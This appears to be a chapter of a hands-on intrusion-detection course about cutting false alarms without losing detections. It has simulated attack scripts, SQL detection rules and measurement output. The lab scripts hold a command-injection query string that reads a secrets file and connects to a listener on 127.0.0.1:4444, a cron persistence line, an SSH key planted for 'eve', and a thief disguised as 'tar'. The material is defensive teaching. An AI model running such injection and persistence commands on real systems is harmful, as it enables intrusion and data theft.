# 06 The alarm that cries wolf

## The problem

Your rules have found every attack that you've shown them. Now they go to a real machine, and in the first night, the telephone rings eleven times. A backup. A report. Another backup. In the second week, somebody mutes it. In the third week, there's an attack, the rule finds it, and nobody looks.

Many of the big break-ins that you've read about went like this. The alarm was there. **A rule that's right but that nobody believes any more is worth nothing.**

## The mental model

- **Attacks are rare, and normal events are many.** So a tiny rate of mistakes makes a huge pile of them. Say your machine has 10 million events a day, a rule is wrong once in 100,000 events, and you're attacked once a month. That's 100 false calls each day, and of 3,000 calls, one is right.
- **Two numbers belong together.** *Of the calls, how many were right?* And: *of the attacks, how many were found?* Each is easy to make perfect if you don't look at the other one. Never call, or always call.
- **An exception is a door.** Each one says: "whoever looks like this may do it." So ask right away who can make themselves look like this.
- **There are three things to change:** the rule, the way in which it calls, and the world. The last one is often the best, and it's the one that people forget.

## The pattern

Record normal days, with attacks in them whose places you know. Measure both numbers. Make each exception as narrow as you can, and tie it to something that an attacker can't choose. Then measure on days that you *haven't* looked at while you were changing things.

## Build it

### Step 1. Two weeks

The machine gets some life: a backup, a new version with an installer, a database that moves, and somebody with a new laptop.

<!-- edit: guest/town.sh -->
~~~bash
    nc -ll -p 5432 -e /bin/true &
~~~
~~~bash
    printf '#!/bin/sh\ntar -c -f /srv/last.tar /srv/orders /srv/settings /etc 2> /dev/null\n' > /srv/backup
    mkdir -p /tmp/new-version && printf '#!/bin/sh\necho "0 3 * * * /srv/backup" > /etc/cron/nightly\n' > /tmp/new-version/setup
    chmod 755 /srv/backup /tmp/new-version/setup
    nc -ll -p 5432 -e /bin/true &
    nc -ll -p 5433 -e /bin/true &
~~~

<!-- edit: actor/src/main.rs -->
~~~rust
        ["ways"] => ways::all(),
        _ => panic!("actor storm N | connect ADDRESS | ways"),
~~~
~~~rust
        ["read", ref files @ ..] => println!("actor: read {}", files.iter().filter(|f| std::fs::read(f).is_ok()).count()),
        ["ways"] => ways::all(),
        _ => panic!("actor storm N | connect ADDRESS | read FILE... | ways"),
~~~

<!-- file: guest/weeks.sh -->
~~~bash
# Two weeks, each in a few seconds, and each with its own recording. Whoever attacks opens /truth/attack before and /truth/over after.
# The rules may not look at these two. They're the answers.
. ./town.sh
town 2> /dev/null
mkdir /truth && touch /truth/attack /truth/over
cat > day.sh <<'EOF'
. ./town.sh
day() { # what happens each day, when all is well
    for id in 101 105 109 113 117 121 125 129 133 137; do ask "/order?id=2026-12-28-$id"; done
    ask "/report?day=2026-12-$1"
    /srv/backup
    cat /etc/cron/nightly
}
attack() { cat /truth/attack; "$@"; cat /truth/over; }
EOF
cat > 1.week <<'EOF'
. ./day.sh
open_shop
day 26
/tmp/new-version/setup
attack ask '/report?day=x;cat+/srv/settings;/srv/actor+connect+127.0.0.1:4444;'
day 27
su ada -c 'echo "my new laptop" >> /home/ada/.ssh/authorized_keys'
killall shop; sed -i 's/5432/5433/' /srv/settings; open_shop # the database has moved
day 28
attack su shop -c '/srv/actor read /srv/orders/* /srv/settings'
day 26
attack sh -c 'echo "* * * * * /srv/actor connect 127.0.0.1:4444" > /etc/cron/clean-up'
day 27
EOF
cat > 2.week <<'EOF'
. ./day.sh
cp /srv/actor /home/ada/tar
open_shop
day 28
attack su ada -c '/home/ada/tar read /etc/passwd; echo "eve" >> /home/ada/.ssh/authorized_keys'
day 26
/tmp/new-version/setup
attack su shop -c '/home/ada/tar read /srv/orders/* /srv/settings'
day 27
attack ask '/report?day=x;id;ls+/srv;'
day 28
EOF
for week in 1 2; do sensor out/week$week.ndjson sh ./$week.week > /dev/null 2>&1; killall shop; done
true
~~~

There are three attacks in each week. The file `/truth/attack` is opened before each one, so `measure.py` knows where they are. The rules don't.

<!-- file: measure.py -->
~~~python
"""measure.py RECORDING...: how often do the rules call somebody, how often are they right, and which attack did they miss?"""
import sqlite3
import sys
from collections import Counter

import rules
import store


def attacks(db: sqlite3.Connection) -> list[tuple[int, int]]:
    """Each attack opened /truth/attack before it began, and /truth/over when it was done."""
    marks = db.execute("SELECT number, what FROM events WHERE kind = 'open' AND what IN ('/truth/attack', '/truth/over') ORDER BY number").fetchall()
    return [(a, b) for (a, first), (b, second) in zip(marks, marks[1:]) if first == "/truth/attack" and second == "/truth/over"]


for path in sys.argv[1:]:
    db = sqlite3.connect(":memory:")
    store.load(path, db)
    found, real = rules.alarms(db), attacks(db)
    calls = [call[0] for call in rules.calls(found)]  # whoever is woken looks at the first event. If that's harmless, they go back to bed
    right = [a for a in calls if any(first < a["number"] < last for first, last in real)]
    alarms, called, good = (Counter(a["rule"] for a in some) for some in (found, calls, right))
    events = db.execute("SELECT count(*) FROM events").fetchone()[0]
    print(f"{path}: {events} events, {len(found)} alarms, {len(calls)} calls, {len(right)} of them right")
    for rule, n in alarms.most_common():
        print(f"    {rule:<20}{n:>4} alarms, {called[rule]:>3} calls, {good[rule]:>2} right")
    for i, (first, last) in enumerate(real, 1):
        by = sorted({a["rule"] for a in right if first < a["number"] < last})
        print(f"    attack {i}: {', '.join(by) or 'NOBODY HAS NOTICED'}")
~~~

### Step 2. Call once

Before you touch any rule: the shop asks its database for each visitor. If that raises an alarm, then it raises the same one a hundred times. Put together what belongs together:

<!-- edit: rules.py -->
~~~python
if __name__ == "__main__":
    for a in alarms(sqlite3.connect(sys.argv[1])):
        print(f"{a['level']:<6} {a['title']}\n       event {a['number']}, user {a['uid']}, {a['kind']} {a['what'] or ''}\n       {a['chain'] or ''}")
~~~
~~~python
def calls(found: list[dict]) -> list[list[dict]]:
    """Alarms of the same rule about the same chain of programs are one story. Nobody has to be woken twice for it."""
    stories: dict[tuple, list[dict]] = {}
    for a in found:
        stories.setdefault((a["boot"], a["rule"], a["chain"]), []).append(a)
    return list(stories.values())


if __name__ == "__main__":
    for first, *more in calls(alarms(sqlite3.connect(sys.argv[1]))):
        again = f", and {len(more)} more like it" if more else ""
        print(f"{first['level']:<6} {first['title']}\n       event {first['number']}, user {first['uid']}, {first['kind']} {first['what'] or ''}{again}\n       {first['chain'] or ''}")
~~~

<!-- run: ./build.sh && ./vm.sh guest/weeks.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh && mkdir -p weeks && cp out/week*.ndjson weeks/ && python3 measure.py weeks/week1.ndjson -->

~~~bash
./build.sh
./vm.sh guest/weeks.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
mkdir -p weeks && cp out/week*.ndjson weeks/
python3 measure.py weeks/week1.ndjson
~~~

~~~text
$ ./build.sh
$ ./vm.sh guest/weeks.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
$ mkdir -p weeks && cp out/week*.ndjson weeks/
$ python3 measure.py weeks/week1.ndjson
weeks/week1.ndjson: 1781 events, 70 alarms, 15 calls, 5 of them right
    strange-connection    35 alarms,   2 calls,  1 right
    secret-read           13 alarms,   4 calls,  2 right
    many-files            12 alarms,   4 calls,  1 right
    service-shell          6 alarms,   1 calls,  0 right
    persistence            3 alarms,   3 calls,  1 right
    program-from-tmp       1 alarms,   1 calls,  0 right
    attack 1: secret-read, strange-connection
    attack 2: many-files, secret-read
    attack 3: persistence
~~~

70 alarms, and only 15 calls. That's a good start, and it costs nothing... or does it? Look at `service-shell`. It had 6 alarms, one of them was the attack, and there was 1 call. The first event of this call was a harmless report. The attack is in there as "one more like it". **Putting things together can hide things, too.** Whoever's woken looks at the first one.

### Step 3. The quick way

It's Monday, everybody's annoyed, and you do what most people do. Who makes the noise? `tar` and `cat`. And the database has a new address:

<!-- edit: rules/strange-connection.sql -->
~~~sql
  AND what <> '127.0.0.1:5432'
~~~
~~~sql
  AND what NOT IN ('127.0.0.1:5432', '127.0.0.1:5433')
~~~

<!-- edit: rules/many-files.sql -->
~~~sql
    SELECT boot, number, count(*) OVER (
~~~
~~~sql
    SELECT boot, number, name, count(*) OVER (
~~~

<!-- edit: rules/many-files.sql -->
~~~sql
WHERE so_far = 21
~~~
~~~sql
WHERE so_far = 21
  AND name NOT IN ('tar', 'cat')
~~~

<!-- edit: rules/secret-read.sql -->
~~~sql
    OR what = '/srv/settings' AND program <> '/srv/shop')
~~~
~~~sql
    OR what = '/srv/settings' AND program <> '/srv/shop')
  AND name <> 'tar'
~~~

<!-- run: python3 measure.py weeks/week1.ndjson -->

~~~bash
python3 measure.py weeks/week1.ndjson
~~~

~~~text
$ python3 measure.py weeks/week1.ndjson
weeks/week1.ndjson: 1781 events, 16 alarms, 11 calls, 5 of them right
    service-shell          6 alarms,   1 calls,  0 right
    persistence            3 alarms,   3 calls,  1 right
    secret-read            3 alarms,   3 calls,  2 right
    many-files             2 alarms,   2 calls,  1 right
    program-from-tmp       1 alarms,   1 calls,  0 right
    strange-connection     1 alarms,   1 calls,  1 right
    attack 1: secret-read, strange-connection
    attack 2: many-files, secret-read
    attack 3: persistence
~~~

From 70 alarms to 16, from 15 calls to 11, and all three attacks are still found. Would you ship it?

## Break it

You've measured on the week that you were looking at while you changed the rules. Now take the other one:

<!-- run: python3 measure.py weeks/week2.ndjson -->

~~~bash
python3 measure.py weeks/week2.ndjson
~~~

~~~text
$ python3 measure.py weeks/week2.ndjson
weeks/week2.ndjson: 1325 events, 9 alarms, 5 calls, 1 of them right
    service-shell          5 alarms,   1 calls,  0 right
    persistence            2 alarms,   2 calls,  1 right
    program-from-tmp       1 alarms,   1 calls,  0 right
    many-files             1 alarms,   1 calls,  0 right
    attack 1: persistence
    attack 2: NOBODY HAS NOTICED
    attack 3: NOBODY HAS NOTICED
~~~

**Nobody has noticed, twice.** In attack 2, somebody copied all orders and the password of the database, with a program that they'd called `tar`. You knew since lesson 04 that a name is something that a process chooses. But on Monday, you were annoyed. And attack 3 is the one that you saw coming: it's in the pile of `service-shell`, behind four harmless reports.

So the first week told you that all is well, and it was wrong. You'd fitted the rules to it. That's why you need a second week that you don't look at until you're done. (People who train models know this rule well.)

### Do it properly

Go through the calls again, one by one, and ask each time: *what would have to be true so that this can't be an attack?*

- **The backup.** Not "it's called `tar`", but "it's `/bin/tar`, started by the shell of `/srv/backup`". Only root can write to these files. If an attacker is root, you have other worries.
- **The report.** It needs a shell, `cat` and `wc`, and nothing else. And it reads one day. A thief reads all of them.
- **The installer.** Why is it in `/tmp`, where everybody can write? There's no good reason. So don't make an exception. **Ask the people to put it elsewhere.** Then the rule may stay as strict as it is.
- **The database.** It has moved. The old address isn't an exception that you add. It's one that you *take out*.
- **Ada's new laptop.** No exception. A new key happens a few times a year, and a call to Ada is cheap: "was that you?"

<!-- edit: rules/service-shell.sql -->
~~~sql
-- high: the shop has started another program
-- Why: it answers questions. It needs nobody's help for that, but an attacker needs it for nearly everything.
-- Do: look at what comes after this program in the chain.
SELECT boot, number FROM events
WHERE kind = 'exec'
  AND program = '/srv/shop'
~~~
~~~sql
-- high: the shop has started something that its report doesn't need
-- Why: the report needs a shell, cat and wc. (The shop's people know that this is ugly.) Anything else is somebody's idea.
-- Do: look at what comes after this program in the chain.
SELECT boot, number FROM events
WHERE kind = 'exec'
  AND (program = '/srv/shop' AND what <> '/bin/sh'
    OR chain LIKE '%> /srv/shop > /bin/sh' AND what NOT IN ('/bin/cat', '/bin/wc'))
~~~

<!-- edit: rules/many-files.sql -->
~~~sql
-- medium: one process has opened more than 20 orders in ten seconds
-- Why: a visitor asks for one order. Whoever takes all of them wants to have them.
-- Do: look at who it was, and count how many. That's the number that your customers will ask for.
SELECT boot, number FROM (
    SELECT boot, number, name, count(*) OVER (
        PARTITION BY boot, pid, start ORDER BY time RANGE BETWEEN 10000000000 PRECEDING AND CURRENT ROW
    ) AS so_far
    FROM events
    WHERE kind = 'open'
      AND what LIKE '/srv/orders/%'
)
WHERE so_far = 21
  AND name NOT IN ('tar', 'cat')
~~~
~~~sql
-- medium: one process has opened more than 20 orders of different days in ten seconds
-- Why: a visitor asks for one order, and the report for one day. Whoever takes all of them wants to have them.
-- Do: look at who it was, and count how many. That's the number that your customers will ask for.
SELECT boot, min(number) FROM (
    SELECT boot, number, pid, start, chain, count(*) OVER last AS so_far,
        min(substr(what, 13, 10)) OVER last <> max(substr(what, 13, 10)) OVER last AS mixed
    FROM events
    WHERE kind = 'open'
      AND what LIKE '/srv/orders/%'
    WINDOW last AS (PARTITION BY boot, pid, start ORDER BY time RANGE BETWEEN 10000000000 PRECEDING AND CURRENT ROW)
)
WHERE so_far > 20
  AND mixed
  AND chain NOT LIKE '%> /srv/backup > /bin/sh > /bin/tar'
GROUP BY boot, pid, start
~~~

<!-- edit: rules/secret-read.sql -->
~~~sql
-- Why: each of these files has one reader.
~~~
~~~sql
-- Why: each of these files has one reader, and the backup.
~~~

<!-- edit: rules/secret-read.sql -->
~~~sql
  AND name <> 'tar'
~~~
~~~sql
  AND chain NOT LIKE '%> /srv/backup > /bin/sh > /bin/tar' -- only root can change these three files
~~~

<!-- edit: rules/strange-connection.sql -->
~~~sql
  AND what NOT IN ('127.0.0.1:5432', '127.0.0.1:5433')
~~~
~~~sql
  AND what <> '127.0.0.1:5433' -- since the database has moved. 5432 is off, so nobody may use it any more
~~~

<!-- edit: rules/persistence.sql -->
~~~sql
  AND (what LIKE '/etc/cron%' OR what IN ('/etc/passwd', '/etc/shadow', '/init') OR what LIKE '%/.ssh/authorized_keys')
~~~
~~~sql
  AND (what LIKE '/etc/cron%' OR what IN ('/etc/passwd', '/etc/shadow', '/init') OR what LIKE '%/.ssh/authorized_keys')
  AND chain NOT LIKE '%> /srv/new-version/setup > /bin/sh' -- the installer, where only root can write
~~~

<!-- edit: guest/town.sh -->
~~~bash
    printf '127.0.0.1:5432\nnot-a-real-password\n' > /srv/settings
    cp shop actor /srv/
    chown -R shop /srv/orders /srv/settings && chmod 600 /srv/settings && chown -R ada /home/ada && chmod 1777 /tmp
    printf '#!/bin/sh\ntar -c -f /srv/last.tar /srv/orders /srv/settings /etc 2> /dev/null\n' > /srv/backup
    mkdir -p /tmp/new-version && printf '#!/bin/sh\necho "0 3 * * * /srv/backup" > /etc/cron/nightly\n' > /tmp/new-version/setup
    chmod 755 /srv/backup /tmp/new-version/setup
~~~
~~~bash
    printf '127.0.0.1:5433\nnot-a-real-password\n' > /srv/settings
    cp shop actor /srv/
    chown -R shop /srv/orders /srv/settings && chmod 600 /srv/settings && chown -R ada /home/ada && chmod 1777 /tmp
    printf '#!/bin/sh\ntar -c -f /srv/last.tar /srv/orders /srv/settings /etc 2> /dev/null\n' > /srv/backup
    mkdir -p /srv/new-version && printf '#!/bin/sh\necho "0 3 * * * /srv/backup" > /etc/cron/nightly\n' > /srv/new-version/setup
    chmod 755 /srv/backup /srv/new-version/setup
~~~

<!-- edit: guest/weeks.sh -->
~~~bash
town 2> /dev/null
~~~
~~~bash
town 2> /dev/null
sed -i 's/5433/5432/' /srv/settings
~~~

<!-- edit: guest/weeks.sh -->
~~~bash
/tmp/new-version/setup
attack ask '/report?day=x;cat+/srv/settings;/srv/actor+connect+127.0.0.1:4444;'
~~~
~~~bash
/srv/new-version/setup
attack ask '/report?day=x;cat+/srv/settings;/srv/actor+connect+127.0.0.1:4444;'
~~~

<!-- edit: guest/weeks.sh -->
~~~bash
/tmp/new-version/setup
~~~
~~~bash
/srv/new-version/setup
~~~

<!-- run: ./vm.sh guest/weeks.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh && cp out/week*.ndjson weeks/ && python3 measure.py weeks/week1.ndjson weeks/week2.ndjson -->

~~~bash
./vm.sh guest/weeks.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
cp out/week*.ndjson weeks/
python3 measure.py weeks/week1.ndjson weeks/week2.ndjson
~~~

~~~text
$ ./vm.sh guest/weeks.sh bin/kernel.o bin/sensor bin/actor bin/shop guest/town.sh
$ cp out/week*.ndjson weeks/
$ python3 measure.py weeks/week1.ndjson weeks/week2.ndjson
weeks/week1.ndjson: 1781 events, 32 alarms, 9 calls, 6 of them right
    strange-connection    25 alarms,   2 calls,  1 right
    secret-read            3 alarms,   3 calls,  2 right
    persistence            2 alarms,   2 calls,  1 right
    service-shell          1 alarms,   1 calls,  1 right
    many-files             1 alarms,   1 calls,  1 right
    attack 1: secret-read, service-shell, strange-connection
    attack 2: many-files, secret-read
    attack 3: persistence
weeks/week2.ndjson: 1325 events, 5 alarms, 4 calls, 4 of them right
    service-shell          2 alarms,   1 calls,  1 right
    persistence            1 alarms,   1 calls,  1 right
    many-files             1 alarms,   1 calls,  1 right
    secret-read            1 alarms,   1 calls,  1 right
    attack 1: persistence
    attack 2: many-files, secret-read
    attack 3: service-shell
~~~

In the second week, each call is right, and each attack is found. In the first week, three calls are wrong, and they're worth having: Ada's key, somebody who changed the settings by hand, and a shop that still spoke to the old database.

Every false alarm that you've understood becomes a test case, and so does each change in what a rule finds:

<!-- edit: cases/quiet-day.scene -->
~~~bash
long=/tmp/$(printf 'b%.0s' $(seq 100)); mkdir -p $long; echo x > $long/f
~~~
~~~bash
long=/tmp/$(printf 'b%.0s' $(seq 100)); mkdir -p $long; echo x > $long/f
ask '/report?day=2026-12-28'
/srv/backup
/srv/new-version/setup
~~~

<!-- edit: cases/shell-in-the-shop.scene -->
~~~bash
# expect: service-shell /bin/sh
~~~
~~~bash
# expect: service-shell /bin/id
~~~

<!-- edit: cases/call-home.scene -->
~~~bash
# expect: service-shell /bin/sh
~~~
~~~bash
# expect: service-shell /srv/actor
~~~

<!-- edit: cases/all-orders.scene -->
~~~bash
# expect: many-files /srv/orders/2026-12-26-120
~~~
~~~bash
# expect: many-files /srv/orders/2026-12-27-100
~~~

<!-- run: ./record.sh && python3 test_rules.py && python3 mutate.py -->

~~~bash
./record.sh
python3 test_rules.py
python3 mutate.py
~~~

~~~text
$ ./record.sh
$ python3 test_rules.py
9 rules, 9 cases: ok
$ python3 mutate.py
15 of 15 noticed
~~~

Be honest about what you've paid. A thief who's in the shop, uses only `cat`, and takes one day at a time doesn't trigger `service-shell` or `many-files` any more. The hole is there because the report needs a shell. As long as the shop does that, no rule can tell the two apart completely. Write it down, and tell the shop's people what their shell costs you.

## Check it

1. A rule calls twice a year and is right each time. Another one calls daily, and is right every tenth time. Which one is better?
2. Why is `chain NOT LIKE '%> /srv/backup > /bin/sh > /bin/tar'` better than `uid <> 0`? The backup runs as root anyway.
3. Your colleague wants to add an exception that ends by itself after 30 days. Good idea?

<details><summary>Answers</summary>

1. You can't tell from this. You also need to know how many attacks each has *missed*, and what they cost. Ten calls for one real attack may be a good price if each takes a minute. It's a bad one if each takes half a night.
2. `uid <> 0` would allow everything that root does. But an attacker who has become root is the case that you care about most. The chain allows one program, started in one way, and for this one purpose.
3. Yes. Most exceptions are made for something temporary, like the move of a database. Nobody ever comes back to take them out. If they end by themselves, then a noise reminds you, and not a break-in.

</details>

**Explain it:** Why does a rule that's hardly ever wrong still make so many false calls? Why do you need a week that you haven't looked at? When do you change the world, and not the rule?

**Read.** [*The Base-Rate Fallacy and its Implications for the Difficulty of Intrusion Detection*](https://dl.acm.org/doi/10.1145/319709.319710), Stefan Axelsson, 1999. The abstract and section 3 are enough. Then do the calculation with the numbers of a machine that you know.
